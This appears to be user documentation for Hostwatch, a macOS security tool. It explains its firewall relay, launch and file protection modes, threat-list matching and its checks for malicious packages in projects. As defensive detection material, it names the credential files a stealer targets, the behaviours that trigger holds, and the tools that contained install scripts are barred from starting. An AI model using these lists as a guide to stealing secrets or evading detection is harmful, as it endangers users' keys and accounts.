1. Hostwatch itself passes.
2. A program you always block Everywhere is blocked (your network too), and with Everywhere on Block, every program
   but the ones you always allow there.
3. Local network (loopback, LAN, link-local, multicast) passes.
4. A known malware address blocks, even if Safe.
5. A pattern marked Suspicious or Dangerous blocks.
6. Safe passes.
7. Then by risk: high-risk blocks, and routine (macOS, trusted developers) passes.
8. A sealed macOS binary that isn't a shell or tool passes.
9. Anything else new is asked about.

What wouldn't simply pass is listed in the Network tab: the last 7 days, at most 500, kept in `firewall-watch.json`.
Each entry is judged again with its pattern's current status. Allow / Block mark the pattern Safe / Suspicious.

:::

#### How Ask and Strict stop connections

In Ask and Strict, Hostwatch sends new outgoing connections through a relay on this Mac, so they can be held or refused. Nothing is decrypted.

- **Covered:** every new outgoing TCP and UDP connection of non-root users.
- **Not covered:** macOS's DNS service, the local network and connections already open.

The relay finds the destination and the program that opened it. You get one question per program, destination and port, however many connections wait.

- **Allowed:** passes and is remembered for 5 minutes.
- **Blocked:** refused.
- **Something new:** refused in Strict. In Ask it waits while a window asks you.

::: details

In Ask and Strict, Hostwatch's collector sends new outgoing connections
through a relay on this Mac, so they can be held or refused. It uses pf rules in the anchor `com.apple/hostwatch`,
which point connections to the relay on port 46110 (loopback only).

- **Redirected:** every new outgoing TCP and UDP connection of non-root users, IPv4 and IPv6, on every interface.
- **Not redirected:** macOS's DNS service, and loopback, LAN, link-local, multicast and CGNAT.
- **Already open:** connections already open aren't touched.

For each connection, the relay finds the original destination and the program that opened it, and for TLS reads the
server name. Nothing is decrypted. There is one question per program, protocol, destination and port, however many
connections wait. The answer:

- **Allowed:** passes, remembered 5 min.
- **Blocked:** refused (1 min).
- **Something new:** refused in Strict. In Ask it waits, with no time limit, while its own window asks **Allow /
  Block**.

:::

#### The firewall's question

When Ask holds a connection, a window in the middle of the screen asks you to allow or block it. It shows what you need to decide.

- **Who started it:** a short trail from the origin, such as a terminal, an app or Claude Code, down to the program.
- **Command line:** the program's own, so *python3.12* shows the script it runs.
- **Your answer:** marks the pattern Safe or Suspicious and answers its other waiting connections.

*Ask Claude* (⌘K) gathers the evidence and shows short advice: *Allow* or *Block* and why, with a 0–100 risk badge. It never answers for you.

::: details

There is one window per question, in the middle of the screen.

It is a Liquid Glass card like macOS's own alerts. It says who started the program: the launch chain as a short trail
from its origin (a terminal, an app, Claude Code) down to the program. It also shows the program's own command line,
so *python3.12* shows the script it runs. Your answer marks the pattern Safe or Suspicious and answers its other
waiting connections.

*Ask Claude* (⌘K) in a question window gathers the same evidence as Ask AI: signature, location, parent, quarantine
and the connection, with the firewall's question first. The window then shows Claude's short advice: **Allow** or
**Block** and why, then the program, the destination and the risks, with a verdict and 0–100 risk badge. It never
answers for you.

:::

#### When the firewall steps back

What happens to waiting connections when you change the mode, when the app isn't running and when the relay fails.

- **Leaving Ask:** waiting connections follow the new mode. Off or Watch lets them pass, Strict refuses them.
- **Without the app:** Strict refuses and Ask passes.
- **Fail-safes:** the redirect is removed when the collector stops or is gone, and at reboot.
- **Self-check:** web access through the relay is tested every 30 s. Two failures remove the redirect and switch back to Watch.

> [!NOTE]
> The firewall doesn't cover programs running as root, macOS's DNS lookups or the local network. Hostwatch itself always passes.

::: details

What happens to waiting connections when you change the mode, when the app isn't running and when the relay
fails.

**Changing mode or losing the app.**

- **Leaving Ask:** what still waits is decided by the new mode. Off or Watch: pass. Strict: refused.
- **Without the app:** Strict refuses and Ask passes.

**Fail-safes.** The redirect is removed:

- when the mode leaves Ask/Strict
- when the collector stops
- by a watchdog, when the collector's process is gone
- at the next collector start (stale rules)
- at reboot
- when a self-check of web access through the relay (every 30 s) fails twice. This also switches the firewall back
  to Watch.

> [!NOTE]
> The firewall doesn't cover programs running as root, macOS's DNS lookups or the local network. Hostwatch itself
> always passes.

:::

#### The firewall and containers

Docker Desktop runs containers in a Linux VM, so the program inside can't be seen. Hostwatch judges these connections by destination instead.

- **Covered tools:** Docker, Podman, OrbStack, Lima and QEMU.
- **Asked once per domain:** each new domain a container reaches is asked about once.
- **Block applies to all:** Block stops it for every container.
- **No free pass:** these gateways never pass just because their signature is trusted.

VMs with bridged or shared (NAT) networking send packets the firewall never sees.

::: details

Docker Desktop runs containers in a Linux VM. On macOS, a container's connection
is opened by Docker's backend (`com.docker.backend`), so the program inside (curl, pip…) can't be seen.

Connections of these VM gateways are judged **per destination**: Docker's backend and vpnkit, Podman's `gvproxy`,
OrbStack's helper, `limactl` and QEMU. The pattern is `TCP pypi.org:443`, not `TCP internet:443`. They never pass on
the gateway's trusted signature.

- **Asked once per domain:** each new domain a container reaches is asked about once ("A Docker container wants to
  connect to pypi.org").
- **Block applies to all:** Block stops it for every container.

VMs with bridged or shared (NAT) networking send packets from the VM's own interface, not from a Mac process, so the
firewall never sees them.

:::

### Steps in when needed

When something looks wrong, pause it, or watch it closely to see what it does.

#### Launch and file protection (Protection)

Protection can stop a launch, or a program reading places like your SSH keys, before it happens. Watch shows what it
would stop. Ask and Strict stop it.

![The Protection overview: the state at the top, then a card each for Launches, Files and Network with its mode and what it stopped or would stop.](../images/site/protection.webp)

The Protection sidebar has four pages:

- **Overview:** the state at a glance, the next step (*Start Watching*, *Pause for 15 Minutes* or *Resume*) and a card per area.
- **Protected Files and Folders:** activity for files, what it found most, then **Global rules** and **App rules**.
- **Network Firewall:** built the same way for connections, with a teal header.
- **Found:** what the rehearsal found, to allow or block.

Each card shows its mode and a chart. Red is what was stopped or would be, grey what was asked about. *24 Hours | 7
Days | 30 Days* switches every chart at once.

::: details

Protection can stop a launch, or a program reading places like your SSH keys, before it happens. Watch shows what it
would stop. Ask and Strict stop it.

The Protection sidebar has four pages:

- **Overview:** shows the state at a glance: a shield that is grey when off, purple while rehearsing, green while
  protecting and orange while paused. It shows the one next step: **Start Watching** turns on Watch everywhere when
  all is off, then **Pause for 15 Minutes** or **Resume**. It has a card per area with its four modes, what the
  chosen one does, today's numbers and how many it found, and links to the other pages. *Found* there shows both
  numbers the sidebar uses: what would be stopped, and everything to review. The Help button explains the modes and
  how quickly Ask and Strict act. The window's subtitle says the same state as the Overview, the firewall included.
- **Protected Files and Folders:** opens the way the Overview does, for its area only. Its header is in the area's
  own colour (indigo for files), with its state as a pill (grey off, purple watching, green protecting, orange
  paused), the mode, one sentence and five facts in one strip. Then comes **Activity**, with the area's chart and
  numbers over the chosen range beside what it **found most**, with *Review in Found*. Below come **Global rules**
  (tinted a light blue) and **App rules**. Its facts are its protected places, the app rules, the place found most
  in, the last program stopped and what waits for you.
- **Network Firewall:** built the same way, with a teal header.
- **Found:** lists what the rehearsal found.

Each area's card has a chart: what was stopped (or would be) in red, what was asked about (or would be) in grey. *24
Hours | 7 Days | 30 Days* above the cards switches all of them: the last 24 hours by hour, or the last week or month
by day.

Each card's two numbers are the totals of its chart. The cards share one scale, so bars side by side compare honestly.
Hover over a bar for its numbers. VoiceOver reads each bar and offers the chart as an Audio Graph. The firewall's
chart counts new destinations by when they were first seen. Hourly counts are kept for 31 days.

The firewall is the third area, beside Launches and Files. The Overview's *Network* card has its four modes and the
same two numbers (what it blocks or would, what it asks about or would). The *Network Firewall* page's header has the
mode, its facts (blocked or would block, passed, your rules, the relay's status, this network and whether you trust
it), and how it decides behind the Help button.

Then its activity with the destinations found most, the connections waiting for your answer (the row's badge counts
them), **Global rules** and **App rules** (every rule you made, on its card), and Networks. *Forget Seen Connections…*
(in the header's ⋯ menu, with a confirmation) starts the list of seen connections again and never touches a rule.
*Found* is the one place to decide what the firewall found, under launches and files, with *Allow* and *Block*, and
its badge counts all three. A long section opens in full with *Show all*.

Hostwatch can show what it would stop: a launch, or a program reading places like your SSH keys. It decides the way
the firewall does. Your decision on the pattern comes first, then its risk, then macOS's own programs pass. Shells,
curl and other programs that run whatever they're told are judged by what they run.

:::

#### Rules for files and destinations

Global rules are for every program. App rules are for one app, so you can keep a single app out of a place or let it in.

- **Global rules for files:** each protected place lets its expected programs pass. *Any other program* gets *Ask me* or *Block*.
- **App rules:** *Add App…* makes a card for one app, with *Allow* or *Block* per place.
- **Which rule wins:** the app's own places first, the most specific first. Then its Every protected place, then Global rules.
- **Global destinations:** on *Network Firewall*, *Add Domain or Address…* takes a domain or IP address. Choose *Firewall decides*, *Allow* or *Block*.
- **Block both ways:** for an address, nothing goes to it or comes from it.

::: details

Global rules are for every program. App rules are for one app.

- **Global rules and App rules for files:** the *Protected Files and Folders* page is built like the firewall's.
  **Global rules** are for every program, tinted light blue as on the firewall's page. Each protected place is a
  built-in group or one of your folders and files. It reads as a sentence: the programs expected there (they always
  pass) and *Any other program: Ask me or Block*. **App rules** has one card per app (*Add App…*, an app covers every
  program inside it). A card has **Every protected place**, with *Protection decides*, *Allow* or *Block* for the
  places Global rules protect. It also has its own places, each Allow or Block, added with **Add Place** ▸ *Allow In*
  or *Block From*: a built-in place, or any folder or file. A place on an app's card needs no protection in Global
  rules: *Block From ~/taxes* keeps that one app out and lets every other program in. The first rule that decides
  wins. First come the app's own places, the most specific first, so SSH keys over your home folder. Then its Every
  protected place. Then Global rules: your decision on the pattern, the programs expected there, the place's choice.
  Programs you always allowed or blocked in a place before are on their cards now. Block acts in Ask and Strict and
  shows as "would block" in Watch. To block every program from a folder, protect it in Global rules and set *Any
  other program* to *Block*.
- **Global destinations:** on the *Network Firewall* page, *Add Domain or Address…* in Global rules takes a domain
  (its subdomains too) or an IP address. You choose what every program meets there: *Firewall decides, Allow or
  Block*. They are your decisions, so they come before threat lists and patterns. The most specific destination
  decides (`api.example.com` over `example.com`). *Firewall decides* leaves it to your firewall mode. What one app
  meets is on its own card under App rules, which wins over these. An address has a fourth choice, **Block both
  ways**. Nothing reaches this Mac from it or goes to it, whatever the firewall's mode, with no exceptions (not for
  the router or this Mac). The devices and ports you blocked from the network map are in the same list.

:::

#### Protection modes: Off, Watch, Ask and Strict

Launches and Files each have four modes. Watch is the default and stops nothing, it only marks what would be stopped.

- **Watch:** marks what would be stopped and counts what would be asked about.
- **Ask:** macOS holds the launch or file open until Hostwatch answers. The AI you chose looks first and lets it go once if sure it's safe.
- **Strict:** stops every launch nobody decided yet, builds included. Watch first to see what it would do.

Otherwise a glass panel asks: *Always Block*, *Block Once*, *Allow Once* or *Always Allow*. With no answer before
macOS's time limit, it is blocked. Shells, interpreters, high-risk programs and your sensitive files are always yours
to decide. Turn the AI check off in *Settings ▸ AI ▸ Protection*.

::: details

Launches and Files each have four modes. Watch is the default and stops nothing.

- **Modes per area:** Launches and Files each have Off, Watch, Ask and Strict. Watch is the default. It stops
  nothing, it marks what would be stopped and counts what would be asked about.
- **Ask and Strict act before it happens.** With Endpoint Security, macOS holds a launch, or an open in a protected
  place, until Hostwatch answers: a blocked program never starts, a blocked file is never read. A question holds it
  while a glass panel asks: *Always Block*, *Block Once*, *Allow Once* or *Always Allow*. Your shell just waits, as
  for a slow program, and there's nothing to resume. Without an answer before macOS's time limit runs out (the
  question counts it down), it is blocked. What Hostwatch can settle by itself never waits. That is its own
  processes, other users' and root's, unprotected files, a place's expected programs, and macOS's own programs except
  the ones that run anything, like shells, curl or python. Without the app connected, everything goes on.
- **AI checks first (Ask):** a paused launch or file access is first looked at by the AI you chose (the on-device
  model or your own server, within 12 seconds). If it is sure it's safe, the program goes on, this time only, and a
  glass notice at the top right says so. It also shows "Checking … with AI" while it looks, whether or not a window
  is open. Otherwise you're asked, with the AI's conclusion as a card (its verdict in colour, its confidence and its
  reason). The question offers *Always Block* (marks the pattern Dangerous), *Block Once* (stops it this time only),
  *Allow Once* and *Always Allow*. Shells, interpreters, high-risk programs and your sensitive files are always
  yours. The pattern stays New for your own decision. Turn it off in *Settings ▸ AI ▸ Protection*.
- **When the app is busy:** if the app doesn't answer within a moment, the launch goes on and Hostwatch pauses it
  right after, the way it did before Endpoint Security, then asks. A build without Apple's entitlement (one you make
  yourself) works that way all the time: a few milliseconds late, a question pausing the program.
- **Careful with Strict for launches.** It stops every launch nobody decided yet, builds included. Watch first:
  its counts on the Overview page show what Ask and Strict would do.

:::

#### Protected files and your own folders

The places a stealer comes for are protected as cards, and you can add any folder or file of your own.

![Protected Files and Folders in Watch: nothing is stopped, and it shows the two times a program called CleanMyDisk would have been asked about.](../images/site/protected-files.webp)

- **Built-in cards:** SSH keys, developer credentials, keychains, browser passwords and cookies, Messages and Mail, and autostart locations.
- **Expected programs:** the programs expected in a place pass. Everyone else is asked or blocked. A card can be off.
- **Your folders and files:** *Add Folder or File…* protects a folder and everything in it, or one file. Only macOS's own programs pass without asking.
- **Letting a program in:** allow it on its card under App rules, or mark its pattern Safe.

::: details

The places a stealer comes for are protected as cards, and you can add any folder or file of your own.

- **Protected files:** cards for SSH keys, developer credentials (cloud, Kubernetes, registries, GitHub, GPG),
  keychains, browser passwords and cookies, Messages and Mail, privacy settings and accounts, and autostart locations
  (writes only). The programs expected there pass. For everyone else a card asks, or blocks. A card can be off.
- **Your folders and files:** *Add Folder or File…* protects any folder (and everything inside it) or a single file.
  Only macOS's own programs (Finder, Spotlight, backups) pass without asking. Each has its own switch, Ask or Block,
  and a remove button. Allow a program there on its card under App rules, or by marking its pattern Safe.

:::

#### What protection found

The *Found* page lists each launch, file access and connection that would be stopped or asked about, so you can decide
them in one place.

- **Filter and sort:** by *Launches*, *Files* or *Connections*, by *Would Stop* or *Questions*, and by how often, how recently or name.
- **Decide:** *Allow* marks the pattern Safe, *Block* marks it Dangerous, the × forgets it. *Decide All* acts on a whole program.
- **Keeps itself short:** an entry that doesn't happen again leaves by itself, a question after a week, a would-be stop after a month.
- **In Events:** a red no-entry sign after the status marks what would be stopped.

*Pause for 15 Minutes* stops everything, rehearsal included.

::: details

The *Found* page lists each launch, file access and connection that would be stopped or asked about.

- **What protection found:** the *Found* page lists each launch, file access and connection that would be stopped or
  asked about, folded by pattern and grouped by program, the programs that would be stopped first. Its header (in
  orange, the attention colour) counts what there is to review, what would be stopped, the questions, the program
  found most and the oldest entry. Filter by *Launches*, *Files* or *Connections* and by *Would Stop* or *Questions*,
  search by program, pattern or destination, and sort by how often, how recently or by name. A program shows its
  first five entries (*Show More* for the rest), and *Decide All* allows, blocks or forgets all of them at once (a
  threat list's match is never allowed in bulk). On each entry, *Allow* marks the pattern Safe, *Block* marks it
  Dangerous (a connection blocks just that destination for that program), and the × forgets it. The entry leaves at
  once, and the same actions are in its context menu. While you work, programs and entries keep their place (new
  ones come after), so nothing moves away from under the pointer: a new sort, filter or search orders them afresh. Deciding it anywhere else does the same.
- **Found keeps itself short:** an entry that doesn't happen again leaves by itself, a question after a week,
  something that would be stopped after a month, a connection not seen for a week. *Forget* in Found's header clears
  what's shown, the questions, entries older than a day, or all of them. Only the list entries go: decisions, rules
  and patterns stay, and what happens again comes back.
- **In Events:** a red no-entry sign after the status marks what would be stopped, with the reason in its tooltip.
  Questions are only counted, so the list stays quiet.
- **Pause for 15 Minutes** stops everything, rehearsal included. The window's subtitle says *Rehearsing*,
  *Protecting* or *Protection paused*.

:::

#### Hold suspicious processes (opt-in)

Optional: when a process does something clearly dangerous, Hostwatch pauses it and asks you whether to let it go on or
stop it. It is off by default. Turn it on in *Settings ▸ Detection ▸ Hold suspicious processes* or from the menu bar icon.

- **Allow:** the process goes on.
- **Always Allow:** the process goes on, and the pattern is marked Safe.
- **Kill:** the process is stopped for good.
- **Ask AI:** an AI looks at the evidence and explains it.

A credential read, a login item, quarantine removal or a swapped binary triggers a hold. With no answer in 60 seconds,
Hostwatch lets it continue by default. It holds only your own processes, at most 5 at once. Events arrive after the
fact, so a quick `curl` can finish first.

::: details

Optional: when a process does something clearly dangerous, Hostwatch pauses it and asks you whether to let it go on
or stop it.

This gives you a chance to stop a harmful step before it finishes. Turn it on in
*Settings ▸ Detection ▸ Hold suspicious processes* or from the menu bar icon. It is off by default.

When an event adds a strong story stage, Hostwatch pauses the process. A floating panel then asks you what to do:

- **Allow:** the process goes on.
- **Always Allow:** the process goes on, and the pattern is marked Safe.
- **Kill:** the process is stopped for good.
- **Ask AI:** an AI looks at the evidence and explains it.

These strong stages trigger a hold:

- a piped or encoded command
- a credential read
- a login item
- quarantine removal
- running a just-dropped file
- a swapped binary

A program that is a new high-risk pattern is held too.

- **No answer in 60 s:** Hostwatch lets the process continue (the default) or kills it. You choose this with
  *If No Answer in 60 s*.
- **Only your processes:** it can't hold root's or other users' processes.
- **Never held:** patterns marked Safe, Hostwatch itself, launchd, system UI (`/System/Library/CoreServices`,
  `/System/Applications`), and terminals or editors.
- **At most 5 holds at once.**
- **Safe signalling:** if the process has exited and its pid now belongs to another program, that program is left
  alone.
- **Fails open:** a process can't stay frozen if Hostwatch quits or crashes, it resumes after about a minute.
  Quitting or turning the hold off resumes everything.
- **Best effort:** events arrive after the fact, so a quick `curl` can finish before it is stopped. Slower steps,
  such as installers, scripts and long downloads, are caught.

:::

#### Watch Closely

Curious what a program really does? Record it, and everything it starts, for a minute, then read a plain summary of
its files, network and system changes.

![Watch Closely: what a program called CleanMyDisk did in a minute.](../images/site/watch.webp)

1. Right-click an event, or choose *Activity ▸ Watch Selected Process Closely…* (⌥⌘W).
2. Hostwatch records it and every process it starts, for 1 minute by default (30 seconds to 5 minutes).
3. Recording ends at the time limit, on *Stop*, or when every watched process has exited.
4. Read the result. **Watch Again** records once more.

**What stands out** comes first, such as persistence, privacy changes, key reads and removed quarantine. **Ask**
explains the result with Claude or Apple's on-device model, with secrets masked. Only the summary is kept, never the
raw events.

::: details

Curious what a program really does? Record it, and everything it starts, for a minute, then read a plain summary of
its files, network and system changes.

1. Right-click an event, or choose Activity ▸ *Watch Selected Process Closely…* (⌥⌘W).
2. Hostwatch records what its process, and every process it starts, does for 30 seconds, 1, 2 or 5 minutes (the
   window's duration menu). The default is 1 minute.
3. Recording ends at the time limit, when you click *Stop*, when every watched process has exited, or when the app
   goes away.
4. Read the result. **Watch Again** records once more.

**What the window shows.** **What stands out** comes first. These are local rules that flag:

- persistence
- privacy changes
- injection into or control of other processes
- privilege changes
- keychains, SSH and cloud keys, browser data
- launch agents
- removed quarantine
- executables made in temporary folders
- mass renames

Below that you see processes as a tree, then network, other processes, persistence, privileges, system, services,
files grouped by folder (changes first) and event counts.

**Ask an AI about it.** When recording ends, **Ask** explains the result with Claude or Apple's on-device model. You
pick with the engine switch, as in Ask AI. The evidence is the summary, most telling first, with the signer and
parent chain. You can edit it before sending, and secrets are masked.

**What is recorded.** About 60 kinds of Endpoint Security events (the macOS interface that reports system activity),
plus the process's network connections:

- file create, write, rename, delete, permissions and quarantine changes
- code loaded and memory made executable
- signals, task ports, debugging and thread injection into other processes
- setuid, sudo, authorization
- XPC and Unix-socket connections
- login items, configuration profiles, privacy (TCC) changes
- kernel extensions, drivers, mounts and more

Only the summary is kept, never the raw events.

:::

### Knows known threats

Public threat lists, checked on your Mac every day.

#### Known threats and exploited macOS vulnerabilities

Once a day Hostwatch checks your Mac against public lists of malware servers and files. It also tells you when your macOS has holes that attackers are actively using.

- **When:** daily, or click *Update Now* in *Settings ▸ Detection*. Nothing about the Mac is sent.
- **What is checked:** every connection, and every untrusted program that starts.
- **Known malware:** a known malware file or tracker domain makes a **Dangerous** story on its own, even for a pattern you marked Safe.
- **On a blocklist:** a broader match needs one more sign before it makes a story.
- **macOS flaws:** a banner lists exploited flaws your last update may not fix, with *Open Software Update*.

Either way the firewall blocks the destination. A list can never make Hostwatch trust anything.

::: details

Once a day Hostwatch fetches public lists of malware servers and files and checks your Mac against them. It also
tells you when your macOS has holes that attackers are actively using.

You can also click *Update Now* in Settings ▸ Detection. The matching happens on this Mac: nothing about the Mac is
sent.

| List | What | Key |
|------|------|-----|
| HaGeZi Threat Intelligence (Medium) | ~320k malware, phishing and C2 domains, ~35k IPs | none |
| Feodo Tracker | active botnet command servers | none |
| ThreatFox | C2 domains, IPs (and ports), URLs' hosts and file hashes, with the malware family (last 7 days, kept 180) | free abuse.ch key |
| MalwareBazaar | malware file SHA-256 (last 48 h, kept 180 days) | free abuse.ch key |
| CISA Known Exploited Vulnerabilities | Apple flaws exploited in the wild | none |

C2 means "command and control": servers that attackers use to steer infected machines.

**What is checked.**

- **Every connection:** its hostname and each parent domain (`a.b.evil.com` → `evil.com`), then its IP and IP:port.
- **Every launch of an untrusted program:** Untrusted means unsigned, ad-hoc, quarantined, or from a download or
  temp folder. The program is hashed (SHA-256, once per file version). With the key, the hash is checked against the
  file lists.

**What a match does.** How sure a match is decides its story stage:

- **Known malware** (proof): a known malware file, a malware tracker's exact domain (ThreatFox, MalwareBazaar), or a
  Feodo Tracker address (dedicated botnet servers). It makes a story on its own and makes it **Dangerous**, even for
  a pattern you marked Safe.
- **On a blocklist** (a sign): any HaGeZi match (its list is broad, ad networks and trackers too) and any other
  address-only match (one address serves many sites). It needs one more sign from another event, and a pattern you
  marked Safe stays quiet.

Either way the firewall blocks the destination.

- The row gets a red `KNOWN BAD` tag in Events and the HUD.
- The domain gets a red badge and risk score 100, with the reason.
- The tray shows a line.
- After each update, the last 30 days of domains, and programs already hashed, are checked again. Matches found this
  way are shown as *contacted earlier*.

**macOS vulnerabilities.** Hostwatch takes CISA's Apple entries for macOS, or for several Apple systems including it.
It compares them with the date of your last macOS update and any update waiting in Software Update.

- CISA doesn't name fixed versions. So a flaw listed before your last update is shown as *likely fixed*.
- Later ones are shown as *fixed by the waiting update* or *not fixed by your last update*.
- A banner in the window and a list show them. The list gives the CVE, component, ransomware use and Apple advisory.
- The tray says when an update fixes exploited flaws.
- Dismissing the vulnerability banner is remembered until another flaw is listed.
- The banner's list has **Open Software Update**.

**Storage.** The abuse.ch key is kept in the Keychain. Lists are cached in
`~/Library/Application Support/Hostwatch/intel`, readable only by you and never executable.

**A download can't become anything but a list.**

- Lists are only read, never run.
- They are fetched over HTTPS, with no cookies or cache. Redirects are followed only within the same server.
- Before a download replaces the previous copy, it must be text. Programs, archives, documents and scripts are
  refused.
- It must be within a plausible size.
- It must have the right shape line by line: ≥ 95% valid domains or IPs. The CISA list needs ≥ 500 entries.
- A list that suddenly shrinks by half or grows five-fold is refused too.
- A refused update keeps the previous list and shows why in Settings ▸ Detection.

**Poisoning can't flag the platforms everything uses.** "Poisoning" means tampering with a list to flag a popular
domain.

- Some names are never flagged by their own domain, nor by a parent-domain match: Apple, Google, Microsoft, GitHub,
  AWS, Cloudflare, Akamai, YouTube and a few others. The same goes for the big social networks: Facebook, Instagram,
  WhatsApp, LinkedIn, TikTok, X, Reddit, Pinterest and Snapchat.
- The social and video networks, and Apple's, Google's and Microsoft's own domains, run every name under them
  themselves. So none of those names is flagged either. A list naming `www.youtube.com` names the platform, not a
  malware server (lists include YouTube links used as lures). Stories and threat-log entries made that way before are
  removed when Hostwatch starts.
- A connection to one of these platforms isn't flagged by its address either. Their servers are shared by everyone
  on them, so an IP list naming one was reported for someone else.
- Local addresses are never matched: private, link-local (`169.254.169.254` is the cloud metadata service), loopback
  and multicast exist on every network, so a list naming one was reported from someone else's. Infected devices on
  your own network are caught by what they do instead: port scans, new devices reaching this Mac, large uploads.
- An IP-only match on a CDN's shared range (Cloudflare, Fastly) is ignored: that address fronts millions of sites.
  A malware domain behind the CDN is still flagged by its name.
- A phishing page on a shared host is still flagged by its full name (`login-apple.github.io`).
- A list can only raise alerts: it can never make Hostwatch trust anything.

**A malicious file on a shared platform doesn't flag the platform.** ThreatFox mostly lists full addresses: one file on
GitHub, one Telegram channel or Steam profile that malware reads its real server from. Hostwatch sees which server a
program connects to, not the file, so matching the whole host would flag everyone who uses GitHub or Telegram.

- Hosts where anyone can publish are never flagged by such an address. That covers GitHub's raw and gist hosts,
  GitLab, Bitbucket, Telegram, Discord, Steam, X, VK, Reddit and Pastebin. It also covers Dropbox, MediaFire, MEGA,
  Google Drive and Sites, OneDrive, the Internet Archive, SourceForge and link shorteners.
- A host whose listed addresses belong to three or more malware families in one download is treated the same way:
  it's shared, whoever runs it.
- An attacker's own server is still flagged, and so is a customer's own subdomain of a platform
  (`abc123.workers.dev`). Anonymous file drops such as catbox are kept on purpose: rare on an ordinary Mac, and a
  real signal.
- What a program then does there is still judged: a new domain, beaconing or an untrusted program calling out each
  raise their own story steps.

:::

#### Malicious packages in your projects

A package from npm, PyPI or another registry runs its code as you. Hostwatch checks every project on your Mac against the list of known malicious packages and tells you where one is.

- **The list:** OSV.dev's malicious packages for seven registries, updated daily.
- **Your projects:** found by Spotlight, plus folders you add in *Protection ▸ Packages*. Lockfiles name every dependency.
- **A match:** an exact name and version, so a **Dangerous** story. Upgrade or remove the package.
- **Ask (the default):** stops a listed package's install script, or an install by its name, before its code runs.
- **Containment:** in Ask and Strict, install scripts can't read your keys and tokens or change login items.

Watch only finds, and says what Ask would have stopped. Try it first if your builds download things.

::: details

A package from npm, PyPI or another registry runs its code as you. When a version turns out to be malicious, it is
usually already installed somewhere: through a dependency of a dependency, in a project you haven't opened for months.

Hostwatch checks every project on your Mac against the list of known malicious packages and tells you where one is.

- **The list:** OSV.dev's malicious packages, fed by the OpenSSF malicious-packages project, for npm, PyPI, Go,
  crates.io, RubyGems, Packagist and NuGet. A list is downloaded only for the languages your projects use: the whole
  list once (npm's is about 220 MB to download and 9 MB kept), then only what changed, daily.
- **Your projects:** found by Spotlight, plus folders you add in Protection ▸ Packages. Lockfiles are read:
  `package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `bun.lock`, `requirements*.txt`, `uv.lock`, `poetry.lock`,
  `Pipfile.lock`, `go.sum`, `Cargo.lock`, `Gemfile.lock`, `composer.lock`, `packages.lock.json`, and the packages in a
  Python virtual environment. Lockfiles name every dependency, not only the ones you chose.
- **When:** a lockfile is checked again within the hour after it changes, and every project is checked again whenever
  a list grows. A bad version already on disk is found the day it is listed.
- **A match** is an exact name and version, so it is proof, not a sign: a **Dangerous** story with the project, the
  package and the list's entry. Protection ▸ Packages lists every match with Show in Finder, the advisory, and
  Dismiss.
- **What to do:** upgrade or remove the package. If its code ran, change the keys and tokens this Mac holds, from
  another computer.

**Stopping installs.** Packages has the modes of the other areas. Watch only finds. In **Ask** (the default),
Hostwatch also stops a listed package before its code runs:

- **Install scripts:** npm, pnpm, yarn and bun run a package's `preinstall`, `install`, `postinstall` and `prepare`
  scripts, Cargo a crate's build script, pip a source package's build, RubyGems a gem's `extconf.rb`. Each is held at
  launch, and a listed package's script is denied. The install fails with an error, and a Dangerous story says which
  package and why.
- **Named installs:** an install of a listed name is denied before the package manager starts. That covers
  `npm install x`, `npx x`, `pnpm dlx x`, `bunx x`, `pip install x`, `uvx x`, `pipx run x`, `cargo add x`,
  `gem install x` and `go get x`. Without a version on the command line, only a package listed for every version is
  stopped (most are).
- **Claude Code:** with the Claude Code guard on, the same commands are blocked before Claude runs them.
- **Strict** also moves a listed npm package that arrived anyway out of the project's `node_modules`, into
  quarantine. Packages ▸ Quarantined puts it back or deletes it. For other languages the story gives the fix.

Stopping needs Endpoint Security, like launch and file protection. Protection ▸ Packages lists what was stopped.

**Containing install scripts.** A list only knows yesterday's attacks. So in Ask and Strict, every process a
package's install script starts, and everything `npx`, `uvx`, `pipx run`, `pnpm dlx`, `yarn dlx` or `bunx` runs, is
contained while it runs:

- It can't read your keys and tokens: SSH keys, cloud and Kubernetes credentials, `.npmrc`, `.pypirc`, `.netrc`, the
  GitHub CLI's login, GPG keys, keychains, AI assistants' logins, crypto wallets, browser passwords and cookies.
  The package manager itself still can: it needs `.npmrc` to log in to your registry.
- It can't change login items, launch agents or shell startup files.
- It can't start AI assistants (`claude`, `gemini`, `q`, `codex`, `copilot`), secret scanners (`trufflehog`,
  `gitleaks`), the keychain tool, `launchctl`, `crontab` or `osascript`.
- With the firewall on Ask or Strict, it can connect only to the package registries, to your own registries (from
  `.npmrc` and pip's config) and to the few hosts native builds download from. Those are nodejs.org, GitHub releases,
  and Puppeteer's and Playwright's browsers. Without the firewall, connections aren't limited.

Each try is a story ("The postinstall script of x 2.0.0 tried to read ~/.ssh/id_rsa. Stopped.") and a line in
Packages ▸ Stopped and contained. In **Watch**, nothing is stopped and the same lines say what Ask would have stopped:
try Watch first if your builds download things.

**Names.** An install by name that is one letter off a well-known package, or off one your projects use
(`expresss`, `reqeusts`), is a story. Claude Code is asked first, and Strict refuses it. An optional check asks the
public registry when a package was first published: one less than a week old is a story, and Claude Code is asked
first. It is off until you turn it on, since it sends the package's name.

Limits: code a package runs later, when you build or start your project, isn't contained. Secrets in environment
variables reach install scripts. A forked process may act for a moment before it is known to belong to a script.

:::

### AI when you want it

AI explains and helps decide, only when you ask, on your Mac or with Claude.

#### Ask AI: is this dangerous?

Not sure about something? Double-click it and an AI looks at the evidence on your Mac and explains in plain words whether it's dangerous.

1. In the activity window, double-click any process, connection or file row. Or right-click it and choose *Ask AI: Is This Dangerous?…*.
2. Review and edit the evidence. Obvious secrets such as tokens, passwords and keys are masked for you.
3. Click the send button (⌘↩).
4. The answer streams in with a *SAFE*, *SUSPICIOUS*, *DANGEROUS* or *UNKNOWN* badge.

With Claude, Hostwatch uses your existing Claude Code login, so no extra API key is needed. By default Claude gets no tools and treats the evidence only as data. A typical question takes about 10 s and costs about $0.02 to $0.05.

::: details

Not sure about something? Double-click it: an AI looks at the evidence on your Mac and explains in plain words whether
it's dangerous.

1. In the activity window, **double-click** any process, connection or file row. Or right-click it →
   **Ask AI: Is This Dangerous?…**.
2. With Claude as the engine, a window opens and collects local evidence (listed below).
3. **Review and edit the evidence before sending.** Obvious secrets are masked automatically: bearer tokens,
   `--password=`, URL credentials, `ghp_`, `sk-` and `AKIA…` keys.
4. Click the send button (⌘↩). It reads **Ask Claude**, **Ask On-Device** or **Ask Again**.
5. The answer streams in, with a **SAFE / SUSPICIOUS / DANGEROUS / UNKNOWN** badge.

The window also has **Re-collect** (gather the evidence again), **Copy Answer** and **Cancel**.

